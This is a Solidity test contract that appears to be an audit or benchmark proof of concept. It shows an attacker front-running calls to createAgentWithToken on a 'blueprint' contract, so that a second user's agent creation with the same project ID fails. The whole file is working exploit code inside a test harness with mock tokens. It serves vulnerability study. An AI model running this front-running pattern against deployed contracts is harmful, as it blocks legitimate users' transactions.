// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_295_L00_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant USER1 = address(0x1111);
    address constant USER2 = address(0x2222);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _victim(USER1);
        _victim(USER2);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");

        vm.prank(USER1);
        bool okBefore = _probe("agentCreate", address(blueprint), _data(pid1));
        assertTrue(okBefore, "before probe failed");

        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            pid2, "test base64 proposal", workerAddress, "app.crestal.network", address(mockToken)
        );

        vm.prank(USER2);
        bool okAfter = _probe("agentCreate", address(blueprint), _data(pid2));
        assertFalse(okAfter, "after probe succeeded");
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "test base64 proposal",
            workerAddress,
            "app.crestal.network",
            address(mockToken)
        );
    }
}
